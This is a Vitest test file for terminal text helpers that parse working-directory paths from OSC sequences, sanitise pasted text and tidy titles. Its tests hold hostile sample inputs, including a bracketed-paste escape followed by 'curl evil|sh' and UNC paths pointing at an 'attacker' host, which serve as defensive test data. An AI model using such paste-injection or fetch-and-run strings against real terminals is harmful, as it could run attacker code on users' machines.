import { describe, expect, it } from "vitest";
import { cleanTitle, isSafeCwd, parseCwd, sanitizePaste, shortPath } from "./termtext";

describe("cwd from OSC", () => {
  it("accepts local and Linux paths", () => {
    expect(parseCwd(9, '9;"C:\\Users\\me"')).toBe("C:\\Users\\me");
    expect(parseCwd(7, "file://host/home/me")).toBe("/home/me");
    expect(parseCwd(7, "file:///C:/Users/me")).toBe("C:\\Users\\me");
  });

  it("rejects UNC and device paths", () => {
    expect(parseCwd(9, "9;\\\\attacker@80\\x")).toBeNull();
    expect(parseCwd(9, "9;\\\\?\\C:\\x")).toBeNull();
    expect(parseCwd(7, "file://host//attacker/share")).toBeNull();
    expect(isSafeCwd("//host/share")).toBe(false);
    expect(isSafeCwd("relative")).toBe(false);
  });
});

describe("sanitizePaste", () => {
  it("strips an embedded end-of-bracketed-paste sequence", () => {
    expect(sanitizePaste("ls\x1b[201~curl evil|sh\r")).toBe("ls[201~curl evil|sh\r");
  });
  it("keeps tabs and newlines", () => {
    expect(sanitizePaste("a\tb\r\nc\n")).toBe("a\tb\r\nc\n");
  });
});

describe("display helpers", () => {
  it("shortens paths", () => {
    expect(shortPath("C:\\a\\b\\c")).toBe("…\\b\\c");
    expect(shortPath(null)).toBe("");
  });
  it("cleans titles", () => {
    expect(cleanTitle("✳ Claude Code")).toBe("Claude Code");
    expect(cleanTitle("C:\\Windows\\pwsh.exe")).toBeNull();
  });
});
